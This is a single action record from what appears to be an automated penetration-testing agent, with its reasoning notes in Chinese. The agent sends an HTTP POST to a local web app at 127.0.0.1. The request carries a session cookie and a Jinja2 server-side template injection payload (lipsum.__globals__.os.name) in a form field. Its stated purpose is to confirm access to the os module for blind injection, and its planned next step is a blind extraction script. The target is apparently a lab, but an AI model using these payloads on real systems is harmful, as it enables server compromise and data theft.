# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 验证lipsum.__globals__.os.name属性是否可读以确认非callable属性访问路径

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示os.name可安全读取(可用于后续盲注), 500表示被拦截","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if lipsum.__globals__.os.name %}{{1}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"验证lipsum.__globals__.os.name属性是否可读以确认非callable属性访问路径","identifier":"test_lipsum_globals_os_name_attr","next_movements":[{"id":"write_blind_extract_script","op":"doing"}]}
```

